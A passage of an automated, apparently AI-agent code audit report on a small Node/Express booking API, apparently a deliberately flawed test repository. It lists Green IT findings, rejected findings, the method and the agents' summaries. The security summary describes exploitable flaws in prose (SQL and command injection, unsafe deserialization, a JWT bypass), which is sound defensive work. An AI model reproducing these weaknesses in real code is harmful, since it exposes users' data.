  COPY src ./src
- **Verification:** confirmed by review — Line 4 `COPY . .` comes before `RUN npm install` at line 5 with no .dockerignore, so any source edit invalidates the dependency layer. The claim about host node_modules/ and data/ being copied is speculative here since neither exists in the repository snapshot, but the cache-invalidation point stands.

### GREEN-12 · 🟡 Minor · Production container runs nodemon (file watcher) instead of node

- **Where:** `Dockerfile:8`
- **Rule:** CNUMR BP (build et conteneurs: pas d'outil de développement en production)
- **Finding:** The image starts the "dev" script, which runs nodemon: a file-watching development tool that stays resident and keeps the process busy, and that also needs the nodemon dependency installed in the image. The production image should only run node. The RUN npm install line also installs every dependency, including the dev tooling.
- **Extract:**

  ```
  CMD ["npm", "run", "dev"]
  ```
- **Fix:** Run node directly and install production dependencies only:
  RUN npm ci --omit=dev
  CMD ["node", "src/server.js"]
- **Verification:** confirmed by review — Line 8 starts the "dev" script, which is `nodemon src/server.js` per package.json, and nodemon is a runtime dependency installed by `RUN npm install`. This is a resource-use concern distinct from SEC-33's privilege concern, so it is not a duplicate; minor is appropriate.

### GREEN-13 · 🟡 Minor · lodash (full library) used for a single function call

- **Where:** `package.json:17`
- **Rule:** CNUMR BP (dépendances: éviter les bibliothèques lourdes pour une seule fonction)
- **Finding:** lodash 4.17.11 is installed in full only for _.sortBy in src/routes/salles.js (line 17). The package is large and the version has critical advisories. A native sort does the same job without a dependency.
- **Extract:**

  ```
  "lodash": "4.17.11",
  ```
- **Fix:** In src/routes/salles.js replace the lodash call with a native sort, then remove lodash from package.json:
  res.json(salles.slice().sort((a, b) => a.nom.localeCompare(b.nom)));
- **Verification:** confirmed by review — src/routes/salles.js line 2 requires the full lodash and line 17 uses only _.sortBy(salles, "nom"), which a native sort could replace. The impact is a one-time install and bundle cost, so minor is correct.

### GREEN-14 · 🟡 Minor · Development tool nodemon declared as a production dependency

- **Where:** `package.json:22`
- **Rule:** CNUMR BP (dépendances: ne pas embarquer les outils de développement en production)
- **Finding:** nodemon is listed under "dependencies" rather than "devDependencies", so every production install pulls in nodemon and its transitive packages (update-notifier, got, and others, several flagged by npm audit). It is only used by the "dev" script.
- **Extract:**

  ```
  "nodemon": "2.0.2",
  ```
- **Fix:** Move it to devDependencies:
  "devDependencies": { "nodemon": "2.0.22" }
  and install with "npm ci --omit=dev" in production.
- **Verification:** confirmed by review — nodemon is in "dependencies" at line 22 and is referenced only by the "dev" script at line 8, so it is a development tool installed in production. The Green IT impact is a one-off install overhead with no per-visit cost, so minor is correct.

### GREEN-15 · 🟡 Minor · Declared dependency "request" is never imported

- **Where:** `package.json:23`
- **Rule:** CNUMR BP (dépendances: supprimer les dépendances inutiles)
- **Finding:** A search for require() across src/ finds no use of "request" (deprecated since 2020). It is dead weight that adds a large transitive tree to every install and image, and it carries critical advisories (SSRF, via form-data, tough-cookie, and others) according to npm audit.
- **Extract:**

  ```
  "request": "2.88.0",
  ```
- **Fix:** Remove the line from package.json (and then regenerate the lockfile):
      "request": "2.88.0",   ← delete
- **Verification:** confirmed by review (severity revised: 🟠 Major → 🟡 Minor) — A search for require() across the JavaScript files finds no use of "request", so the dependency declared at line 23 is dead. Its cost is a one-time install and image size overhead rather than a recurring per-visit waste, so the rating is lowered from major to minor.

### GREEN-16 · 🟡 Minor · Missing index on reservations.salle_id (and debut)

- **Where:** `src/db.js:27`
- **Rule:** CNUMR BP (back-end: index sur les colonnes filtrées)
- **Finding:** reservations.salle_id is filtered on for every room in the listing (src/routes/salles.js line 14), and debut is filtered on every 10 seconds by the reminder job, but the table has no index on either column. Every filter is a full table scan.
- **Extract:**

  ```
  db.run(`CREATE TABLE IF NOT EXISTS reservations (
  ```
- **Fix:** Add after the table creation in initialiser():
  db.run("CREATE INDEX IF NOT EXISTS idx_reservations_salle ON reservations(salle_id)");
  db.run("CREATE INDEX IF NOT EXISTS idx_reservations_debut ON reservations(debut)");
- **Verification:** confirmed by review — The table has no index on salle_id (src/db.js lines 27-37, no CREATE INDEX anywhere), and src/routes/salles.js line 14 runs one "WHERE salle_id = ..." query per room, so the claim about salle_id holds. The claim about debut is inaccurate: src/jobs/rappels.js line 7 runs "SELECT * FROM reservations" with no WHERE clause and filters debut in JavaScript, so an index on debut would not be used by that job.

### GREEN-17 · 🟡 Minor · CSV built by repeated string concatenation

- **Where:** `src/routes/export.js:21`
- **Rule:** CNUMR BP (code: structures de données et concaténation efficaces)
- **Finding:** Each row rebuilds the growing CSV string with "csv = csv + ...", which creates a long chain of intermediate strings and costs CPU and memory as the table grows. Collecting the lines in an array and joining once is the expected pattern.
- **Extract:**

  ```
  csv = csv + [l.id, l.salle_id, l.utilisateur_id, l.debut, l.fin, l.motif, l.statut, l.tarif].join(";") + "\n";
  ```
- **Fix:** const lignesCsv = ["id;salle;utilisateur;debut;fin;motif;statut;tarif"];
  for (const l of lignes) lignesCsv.push([l.id, l.salle_id, l.utilisateur_id, l.debut, l.fin, l.motif, l.statut, l.tarif].join(";"));
  const csv = lignesCsv.join("\n") + "\n";
- **Verification:** confirmed by review — Line 21 does use csv = csv + ... inside the loop, a deviation from the array-and-join pattern. Modern JS engines handle this with rope strings, so the cost is low and the finding is correctly minor.

### GREEN-18 · 🟡 Minor · Generated exports accumulate indefinitely and are written synchronously

- **Where:** `src/routes/export.js:23`
- **Rule:** RGESN (données: limiter la conservation des données); CNUMR BP (stockage et durée de conservation)
- **Finding:** Each call writes a new CSV and a ZIP into exports/ and nothing ever removes them, so the directory grows without limit and keeps copies of reservation data (users, motifs). The write is also synchronous and blocks the event loop for every other request while it runs.
- **Extract:**

  ```
  fs.writeFileSync(path.join(DOSSIER, nom + ".csv"), csv);
  ```
- **Fix:** Write asynchronously and delete the intermediate CSV and old archives, for example after the zip step: await fs.promises.writeFile(...), then fs.promises.unlink(csvPath), plus a scheduled purge of files older than a set retention period.
- **Verification:** confirmed by review (severity revised: 🟠 Major → 🟡 Minor) — Nothing in export.js deletes generated CSV or ZIP files, so files accumulate. However the claim that each call writes a new file is overstated: the default nom "reservations" overwrites the same file, so growth happens only with distinct nom values. The synchronous write is a small blocking cost, so the severity is reduced to minor.

### GREEN-19 · 🟡 Minor · Confirmation e-mail template read from disk on every send

- **Where:** `src/utils/mail.js:26`
- **Rule:** CNUMR BP (back-end: pas de lecture synchrone répétée; mise en cache des ressources); RGESN (Back-end: traitements)
- **Finding:** The HTML template is re-read synchronously from disk for every confirmation e-mail, although its content never changes. This is repeated I/O on each reservation request.
- **Extract:**

  ```
  const modele = fs.readFileSync(path.join(__dirname, "../templates/confirmation.html"), "utf8");
  ```
- **Fix:** Read the template once at module load and reuse it:
  const modele = fs.readFileSync(path.join(__dirname, "../templates/confirmation.html"), "utf8");
  (then in confirmation(): const html = modele.replace(/{{numero}}/g, idReservation);)
- **Verification:** confirmed by review — Line 26 calls fs.readFileSync on the confirmation template on every call, and confirmation() is invoked on each reservation POST (reservations.js line 30). The template is only 1.1 kB, so the waste is small and minor severity is correct.

## Findings rejected by the verification

These findings were proposed by an axis agent then rejected by the review. They are listed for transparency: they do not count in the summary.

| Id | Axis | Proposed finding | Location | Reason for rejection |
|---|---|---|---|---|
| REJ-01 | Security | morgan 1.9.0 has critical log injection and code injection advisories | `package.json:19` | server.js line 22 uses morgan("dev"), which logs only method, URL, status, response time and content length, not :remote-user or quoted header fields, so the claimed log forging path through the Authorization header does not exist. The "critical code injection" advisory is not supported by anything in the repository. |
| REJ-02 | Green IT | Static exports served without a Cache-Control policy | `src/server.js:28` | The finding is speculative in its green impact: express.static already sends an ETag and revalidates, the export files are rarely fetched, and the finding itself concedes that the cache lifetime must stay short. It also duplicates the same line-28 location as SEC-09 on a different axis, with no meaningful waste demonstrated. |

## Method and limits

1. **Inventory** (code, no model): file tree, weight and dimensions of the files, detection of generated code, npm manifests, `gitleaks` and `npm audit`.
2. **One agent per axis**: each one explores the repository on its own with read tools (`list_files`, `read_file`, `search`) and a checklist taken from the standards (RGAA/WCAG, OWASP, RGESN/CNUMR).
3. **Verification**: an automatic check finds each quoted extract in its file and realigns the line number; then a contradicting agent reads the code again and confirms, corrects or rejects each finding.
4. **Report**: sorted by axis and severity, with a summary written from the retained findings only.

The audit is static: the code is neither run nor rendered in a browser. Contrasts are computed from the colors declared in the CSS, and weights are those of the repository files, not those of a loaded page. The values of the quoted secrets are masked.


### Agent summaries

<details><summary>Accessibility</summary>

## Accessibility audit summary

**Scope.** This repository is a Node/Express JSON API. Its only interface artefact is `src/templates/confirmation.html`, an HTML email built by `src/utils/mail.js` (`confirmation()`) and sent from `src/routes/reservations.js` after each reservation. I read that template in full, plus the code that renders or triggers it (`mail.js`, `reservations.js`, `server.js`, `export.js`, `preferences.js`, `jobs/rappels.js`). No HTML pages, forms, scripts, stylesheets or UI components exist elsewhere, so the forms, keyboard, ARIA, live-region and motion checks do not apply. The other routes return JSON only and were not read line by line, since they fall outside the accessibility axis.

**Pre-scan items, checked in the file:**
- Missing `lang` on `<html>`: confirmed (finding 4).
- Missing `<title>`: confirmed (finding 5).
- No landmarks and no headings: confirmed. Reported only as the heading finding (finding 7), since landmarks are not meaningful in a single-message email.
- Logo `<img>` without alt: confirmed (finding 1).
- "cliquez ici" link: confirmed (finding 2).
- Contrast: the pre-scan checked 0 pairs. I computed the footer pair myself: #bbbbbb on #ffffff gives about 1.92:1, which fails 4.5:1 (finding 3).

**Additional problems found by reading the code:**
- Reservation status shown only by an orange colour swatch (finding 6, WCAG 1.4.1).

**Findings reported (7):**
1. Logo image without alt (major, RGAA 1.1)
2. Non-descriptive link "cliquez ici" (major, RGAA 6.1)
3. Footer contrast 1.92:1 (major, RGAA 3.2)
4. Status conveyed by colour only (major, RGAA 3.1)
5. Missing `lang` attribute (major, RGAA 8.3)
6. Missing `<title>` (minor, RGAA 8.5)
7. Reservation number not a heading (minor, RGAA 9.1)

**Not reported, and why:**
- The template uses a layout `<table>` without `role="presentation"`. This is standard practice for HTML emails, and I judged its impact too low to report.
- Viewport and zoom checks do not apply to an email.

**Not verifiable without rendering:**
- How the email actually renders in Outlook, Gmail or Apple Mail, and whether they strip the inline styles, which would change the status and contrast findings.
- Whether the remote logo loads and whether the reading order holds in a screen reader.
- The contrast of the title and body text: the colours used there (#333333 on white and the dark blue header) look compliant, but I did not compute them since the pre-scan did not list them.

</details>

<details><summary>Security</summary>

The audit is complete. I recorded 43 findings on the security axis: 14 critical, 14 major and 15 minor. Every source file on this axis was read in full, along with `.env`, `.env.example`, `.gitignore`, `.gitattributes`, the Dockerfile, `package.json` and the README. `exports/.gitkeep` is an empty placeholder.

**What I examined**
- **Secrets:** the committed `.env` holds a real JWT secret and SMTP password. `mail.js` and `auth.js` also fall back to hardcoded secrets. gitleaks missed all of them.
- **Injection:** SQL concatenation in login (`auth.js`) and in the public salle search (`salles.js`). Shell command built from user input in the export archive (`export.js`). Path traversal in both the read and the write of export files. Unsafe deserialization of the `prefs` cookie with `node-serialize`, which runs on every request.
- **Authentication and sessions:** `jwt.decode` is used instead of `jwt.verify`, which allows a complete authentication bypass. Passwords are hashed with unsalted MD5. No login throttling. No JWT expiration. The login response returns the password hash. Plaintext passwords are logged at registration.
- **Access control:** no ownership check on reservation read, update and delete. Mass assignment on PUT lets any user change status, price and owner. The export directory is published without authentication with directory listing enabled.
- **Configuration:** stack traces returned to clients, wildcard CORS with credentials, no helmet, 50 MB body limit, SMTP without enforced TLS.
- **Container:** `.env` copied into the image (no `.dockerignore`), unpinned `node:latest`, root user, dev server as the entry point.
- **Dependencies:** one finding per vulnerable direct dependency, with its line in `package.json` (12 findings). Also a missing lockfile.

**What I could not verify without running the code**
- Whether the `.env` file is actually in the git index. The inventory lists it as a repository file and `.gitignore` does not exclude it, but I could not run git to confirm.
- Whether the exploits work as written: the SQL injection payloads, the `node-serialize` payload, the command injection and the traversal depend on the runtime and the installed versions. I did not run the server.
- Whether `sqlite3` 4.0.6 and `node-serialize` install and run on a current Node version.
- Whether the `/api/export` routes are reachable through the same server without other middleware. I read the routes and `server.js` and found no other gate.

**Points I noticed but did not report**
- The password reset (`/mot-de-passe-oublie`) sends a token that is never stored or checked, and no reset route exists. The flow is non-functional rather than an exploitable flaw, so I left it out.
- Registration has no password policy and no e-mail format check.
- `dotenv` is required in `server.js` but not declared in `package.json`. This is a functional defect, not a security one.
- The `prefs` cookie writer (`ecrire`) is never called, so the cookie has no HttpOnly, Secure or SameSite flags. Since nothing sets it, I did not report it.

</details>

<details><summary>Green IT</summary>

## Green IT audit summary

**Examined:** I read every source file in full: `server.js`, `db.js`, the four route files, the middleware, `rappels.js`, `mail.js`, `preferences.js`, the e-mail template, `package.json`, the `Dockerfile`, `.gitignore`, `.gitattributes` and `.env.example`. I also checked each declared dependency against the `require()` calls. This repository is an API only, so the client-side checks (images, fonts, third-party scripts, polling from the browser, scroll listeners) do not apply. There is no CI configuration to review.

**Reported:** 20 findings, 9 major and 11 minor, grouped as follows.
- **Server queries and jobs:** the room listing runs an N+1 query per room and returns the full reservation history with no limit. The reminder job polls every 10 seconds, loads the whole table each time and runs an extra user query per row. `salle_id` and `debut` have no index.
- **Exports:** the archive loads the whole table and builds the CSV by repeated concatenation. Exports accumulate without deletion, and both the write and the download use synchronous file I/O.
- **Delivery:** there is no compression middleware, and static exports have no `Cache-Control` lifetime.
- **Dependencies:** `request` is declared but never imported. `nodemon` is in `dependencies`. `lodash` is installed in full for one call. There is no lockfile.
- **Docker:** `node:latest` is an unpinned full image with a single stage. `COPY . .` runs before the install, and there is no `.dockerignore`. The container runs `nodemon`.
- **Repository:** the generated export files are not ignored by git.

Several findings describe the work done per request or per job. The severity follows the impact on each run, not on a measured weight.

**Not verified (needs running the code or measuring):**
- The actual size of the Docker image and of `node_modules`, which requires building the image.
- The real cost of the N+1 queries and of the 10-second job, which depends on the data volume. I did not measure timings.
- The `sqlite3@4.0.6` native build, which may compile from source on a modern Node and add build tooling to the image. This needs a build to confirm.
- The weight of the remote logo in the e-mail template. The file is not in the repository, so I could not check it against the 180 px display width.
- Whether the export files are deleted outside the code, for example by a cron job or a volume.

**Outside my axis, passed to the other agents:**
- `dotenv` is required in `server.js` but not declared in `package.json`.
- `.env` holds a JWT secret and an SMTP password, which are committed.
- The `prefs` cookie is passed to `node-serialize.unserialize`, which can execute code. This runs on every request.
- SQL is built by string concatenation in the login, search and archive routes.
- The JSON body limit is 50 MB.
- The password hashing uses MD5.
- The reset-password route uses an unauthenticated token that is never stored.

</details>

### Cost of the audit

86 model requests in 256 s: 833,596 input tokens (including 577,491 read from the cache) and 123,774 output tokens.

## Appendix — repository inventory

<details><summary>Inventory given to the agents</summary>

```
Repository: audit-02-api-node (commit 1f7f724)
19 files, 16.0 kB in total (excluding .git and node_modules).

## Files
- .env — 230 B, 8 lines
- .env.example — 114 B, 8 lines
- .gitattributes — 60 B, 5 lines
- .gitignore — 20 B, 3 lines
- Dockerfile — 95 B, 9 lines
- exports/.gitkeep — 0 B, 1 lines
- package.json — 697 B, 28 lines
- README.md — 1.1 kB, 38 lines
- src/db.js — 1.1 kB, 43 lines
- src/jobs/rappels.js — 875 B, 27 lines
- src/middleware/authentification.js — 638 B, 21 lines
- src/routes/auth.js — 1.8 kB, 50 lines
- src/routes/export.js — 1.3 kB, 38 lines
- src/routes/reservations.js — 2.0 kB, 60 lines
- src/routes/salles.js — 1.2 kB, 40 lines
- src/server.js — 1.6 kB, 51 lines
- src/templates/confirmation.html — 1.1 kB, 32 lines
- src/utils/mail.js — 1.6 kB, 43 lines
- src/utils/preferences.js — 541 B, 18 lines

## npm manifests
- package.json (reservsalles-api) — lockfile MISSING
  - dependencies: body-parser@1.18.2, cookie-parser@1.4.3, cors@2.8.4, express@4.16.0, jsonwebtoken@8.5.0, lodash@4.17.11, moment@2.24.0, morgan@1.9.0, node-serialize@0.0.4, nodemailer@6.4.2, nodemon@2.0.2, request@2.88.0, serve-index@1.9.1, sqlite3@4.0.6
  - devDependencies: none

## gitleaks (secret detection)
No secret detected by gitleaks (which does not prove there is none).

## npm audit (known vulnerabilities of the dependencies)
Direct dependencies (declared in the package.json):
- body-parser <=1.20.8 — high — body-parser vulnerable to denial of service when url encoding is enabled; body-parser vulnerable to denial of service when invalid limit value silently disables size enforcement; body-parser vulnerable to Denial of Service via trailing bytes after a compressed request body; via qs — fix: express@4.22.3 [package.json]
- cookie-parser 1.0.1 - 1.4.6 — low — via cookie — fix: cookie-parser@1.4.7 [package.json]
- express <=4.21.2 || 5.0.0-alpha.1 - 5.0.0 — high — express vulnerable to XSS via response.redirect(); Express.js Open Redirect in malformed URLs; via body-parser; via cookie — fix: express@4.22.3 [package.json]
- jsonwebtoken <=8.5.1 — high — jsonwebtoken unrestricted key type could lead to legacy keys usage ; jsonwebtoken's insecure implementation of key retrieval function could lead to Forgeable Public/Private Tokens from RSA to HMAC; jsonwebtoken vulnerable to signature validation bypass due to insecure default algorithm in jwt.verify() — fix: jsonwebtoken@9.0.3 (major version bump) [package.json]
- lodash <=4.17.23 — critical — Command Injection in lodash; Prototype Pollution in lodash; Regular Expression Denial of Service (ReDoS) in lodash; lodash vulnerable to Code Injection via `_.template` imports key names — fix: lodash@4.18.1 [package.json]
- moment <=2.29.3 — high — Path Traversal: 'dir/../../filename' in moment.locale; Moment.js vulnerable to Inefficient Regular Expression Complexity — fix: moment@2.31.0 [package.json]
- morgan <=1.12.0 — critical — Code Injection in morgan; morgan vulnerable to Log Forging via unneutralized control characters in :remote-user; morgan vulnerable to Log Forging via unescaped Unicode line separators; morgan vulnerable to Log Injection via unescaped double quote in quoted log fields — fix: morgan@1.12.1 [package.json]
- node-serialize * — critical — Code Execution through IIFE in node-serialize — no fix published [package.json]
- nodemailer <=10.1.3 — critical — Header injection in nodemailer; Command injection in nodemailer; nodemailer ReDoS when trying to send a specially crafted email; Nodemailer: Email to an unintended domain can occur due to Interpretation Conflict — fix: nodemailer@10.6.3 (major version bump) [package.json]
- nodemon 1.3.5 - 2.0.16 || 2.0.18 — moderate — via update-notifier — fix: nodemon@2.0.22 [package.json]
- request * — critical — Server-Side Request Forgery in Request; via form-data; via qs; via tough-cookie — fix: sqlite3@4.2.0 [package.json]
- sqlite3 2.2.0 - 5.0.2 — high — via node-pre-gyp; via request — fix: sqlite3@4.2.0 [package.json]
Vulnerable transitive dependencies (pulled by the previous ones): boxen (high), cookie (low), cross-spawn (critical), execa (high), form-data (critical), got (moderate), latest-version (moderate), node-pre-gyp (high), on-headers (low), package-json (moderate), path-to-regexp (high), qs (high), send (low), serve-static (low), tar (critical), term-size (high), tough-cookie (moderate), update-notifier (high), uuid (moderate).

## Accessibility pre-scan
Static pre-scan computed by code, for the accessibility agent. These are starting points: check each one in the file before reporting it, and look for what a static scan cannot see. Headings inside a template loop are counted once.

### Pages (templates assembled with their includes)
- src/templates/confirmation.html
  - <html lang>: MISSING (src/templates/confirmation.html:2)
  - <title>: MISSING
  - landmarks: none (no <main>)
  - headings: none; 0 h1
  - skip link as first link: no

### Elements and focus
- src/templates/confirmation.html:10 — img without alt — <img src="https://reservsalles.villebrune.example/img/logo-mairie.png"> has no alt attribute
- src/templates/confirmation.html:21 — unclear link text — <a> text "cliquez ici" does not make sense out of context

### Contrast (WCAG 1.4.3, computed from the declared CSS colors: 0 text/background pair(s) checked)
No pair below the required ratio.
```

</details>
